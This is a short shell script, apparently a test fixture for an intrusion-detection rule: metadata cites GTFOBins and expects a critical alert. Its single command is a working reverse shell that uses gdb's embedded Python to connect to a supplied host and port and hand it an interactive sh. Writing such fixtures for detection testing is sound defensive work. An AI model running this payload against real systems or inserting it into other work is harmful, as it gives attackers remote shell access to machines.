#!/bin/sh
# @file gdb-python.sh
# @brief The python inside gdb connects and starts sh on the connection.
# @author Santiago Caicedo
#
# source: GTFOBins, gdb, reverse shell
# mode: reverse-tcp
# needs: gdb
# expect: alert
# rule: R1
# severity: critical

RHOST="$1" RPORT="$2" exec gdb -nx -batch -ex 'python import os,socket,subprocess;s=socket.socket();s.connect((os.environ["RHOST"],int(os.environ["RPORT"])));subprocess.call(["sh","-i"],stdin=s.fileno(),stdout=s.fileno(),stderr=s.fileno())'
